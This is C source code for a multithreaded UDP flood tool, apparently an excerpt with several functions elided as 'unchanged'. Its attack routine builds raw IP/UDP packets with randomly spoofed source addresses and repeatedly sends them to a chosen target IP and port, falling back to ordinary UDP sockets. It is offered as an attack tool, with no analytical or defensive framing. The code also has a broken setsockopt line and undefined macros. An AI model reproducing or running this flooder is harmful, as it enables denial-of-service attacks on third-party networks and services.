#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <ctype.h>
#include <sys/socket.h>
#include <netinet/udp.h>
#include <netinet/ip.h>
#include <errno.h>

// ... [ANSI color codes and watermark same as before] ...

// Base64 Decoder (same as before)
void base64_decode(const char *encoded, char *decoded) {
    // ... unchanged ...
}

void show_watermark() {
    // ... unchanged ...
}

void usage() {
    // ... unchanged ...
}

struct thread_data {
    char *ip;
    int port;
    struct timespec end_time;
};

// Create socket with raw fallback
int create_attack_socket(int *is_raw) {
    // Try raw socket first
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock >= 0) {
        int hincl = 1;
        if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &hincl, sizeof(hincl)) {
            close(sock);
        } else {
            *is_raw = 1;
            return sock;
        }
    }

    // Fallback to normal UDP socket
    sock = socket(AF_INET, SOCK_DGRAM, 0);
    *is_raw = 0;
    return sock;
}

// Attack function with socket fallback
void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    int sock, is_raw_socket;
    struct sockaddr_in server_addr;
    char packet[sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE];
    char *payload = packet + sizeof(struct iphdr) + sizeof(struct udphdr);
    char src_ip[16];

    if ((sock = create_attack_socket(&is_raw_socket)) < 0) {
        fprintf(stderr, RED "Socket creation failed in thread %ld\n" RESET, pthread_self());
        free(data);
        pthread_exit(NULL);
    }

    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    server_addr.sin_addr.s_addr = inet_addr(data->ip);

    // Generate random source IP
    srand(time(NULL) ^ pthread_self());
    snprintf(src_ip, sizeof(src_ip), "%d.%d.%d.%d", 
             rand() % 256, rand() % 256, rand() % 256, rand() % 256);

    if (is_raw_socket) {
        // Construct full packet for raw socket
        struct iphdr *iph = (struct iphdr *)packet;
        struct udphdr *udph = (struct udphdr *)(packet + sizeof(struct iphdr));
        
        // Setup headers
        iph->ihl = 5;
        iph->version = 4;
        iph->tos = 0;
        iph->tot_len = sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE;
        iph->id = htonl(rand() % 65535);
        iph->frag_off = 0;
        iph->ttl = 255;
        iph->protocol = IPPROTO_UDP;
        iph->check = 0;
        iph->saddr = inet_addr(src_ip);
        iph->daddr = server_addr.sin_addr.s_addr;
        
        udph->source = htons(rand() % 65535);
        udph->dest = htons(data->port);
        udph->len = htons(sizeof(struct udphdr) + PAYLOAD_SIZE);
        udph->check = 0;
        
        // Fill payload
        memset(payload, rand() % 256, PAYLOAD_SIZE);  // Random content
    } else {
        // Normal socket just needs payload
        memset(packet, rand() % 256, PAYLOAD_SIZE);  // Random content
    }

    int packet_size = is_raw_socket ? 
        (sizeof(struct iphdr) + sizeof(struct udphdr) + PAYLOAD_SIZE) : 
        PAYLOAD_SIZE;
    
    struct timespec now;
    int send_interval = 50000; // 50ms between packets

    printf(MAGENTA "[Thread %ld] %s attack on %s:%d\n" RESET, 
           pthread_self(), 
           is_raw_socket ? "Raw socket" : "Normal UDP", 
           data->ip, data->port);

    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (now.tv_sec > data->end_time.tv_sec || 
            (now.tv_sec == data->end_time.tv_sec && now.tv_nsec >= data->end_time.tv_nsec)) {
            break;
        }
        
        // Update headers with new random values for raw sockets
        if (is_raw_socket) {
            struct iphdr *iph = (struct iphdr *)packet;
            struct udphdr *udph = (struct udphdr *)(packet + sizeof(struct iphdr));
            iph->id = htonl(rand() % 65535);
            udph->source = htons(rand() % 65535);
        }
        
        sendto(sock, packet, packet_size, 0, 
               (struct sockaddr *)&server_addr, sizeof(server_addr));
        
        usleep(send_interval);
    }

    printf(CYAN "[Thread %ld] Attack finished\n" RESET, pthread_self());
    close(sock);
    free(data);
    pthread_exit(NULL);
}

// ... [create_thread_pool and main unchanged] ...